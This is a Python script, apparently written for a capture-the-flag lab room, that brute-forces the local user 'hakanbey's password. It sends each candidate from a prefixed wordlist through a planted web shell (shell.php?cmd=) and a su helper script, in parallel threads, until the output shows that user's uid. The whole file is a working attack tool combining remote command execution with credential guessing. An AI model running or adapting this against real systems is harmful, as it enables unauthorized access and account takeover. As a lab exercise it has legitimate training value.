#!/usr/bin/env python3
"""Testa candidatos derivados da lista da sala contra su na Lab Machine."""

import argparse
import shlex
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from urllib.parse import urlencode
from urllib.request import Request, urlopen


def check(ip: str, candidate: str) -> str | None:
    command = f"python3 different_su.py hakanbey {shlex.quote(candidate)} id"
    url = f"http://{ip}/shell.php?{urlencode({'cmd': command})}"
    request = Request(url, headers={"Host": "subdomain.adana.thm"})
    try:
        with urlopen(request, timeout=16) as response:
            output = response.read().decode("utf-8", errors="replace")
    except Exception:
        return None
    return candidate if "uid=1000(hakanbey)" in output else None


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("ip", help="IP da Lab Machine")
    parser.add_argument("wordlist", help="wordlist.txt do diretório announcements")
    parser.add_argument("--prefix", default="123adana")
    parser.add_argument("--workers", type=int, default=24)
    args = parser.parse_args()

    with open(args.wordlist, encoding="utf-8", errors="ignore") as source:
        words = (line.strip() for line in source if line.strip())
        with ThreadPoolExecutor(max_workers=args.workers) as pool:
            active = set()
            for _ in range(args.workers):
                try:
                    active.add(pool.submit(check, args.ip, args.prefix + next(words)))
                except StopIteration:
                    break
            while active:
                finished, active = wait(active, return_when=FIRST_COMPLETED)
                for job in finished:
                    candidate = job.result()
                    if candidate:
                        print(candidate)
                        return
                    try:
                        active.add(pool.submit(check, args.ip, args.prefix + next(words)))
                    except StopIteration:
                        pass
    print("Nenhum candidato aceito.")


if __name__ == "__main__":
    main()
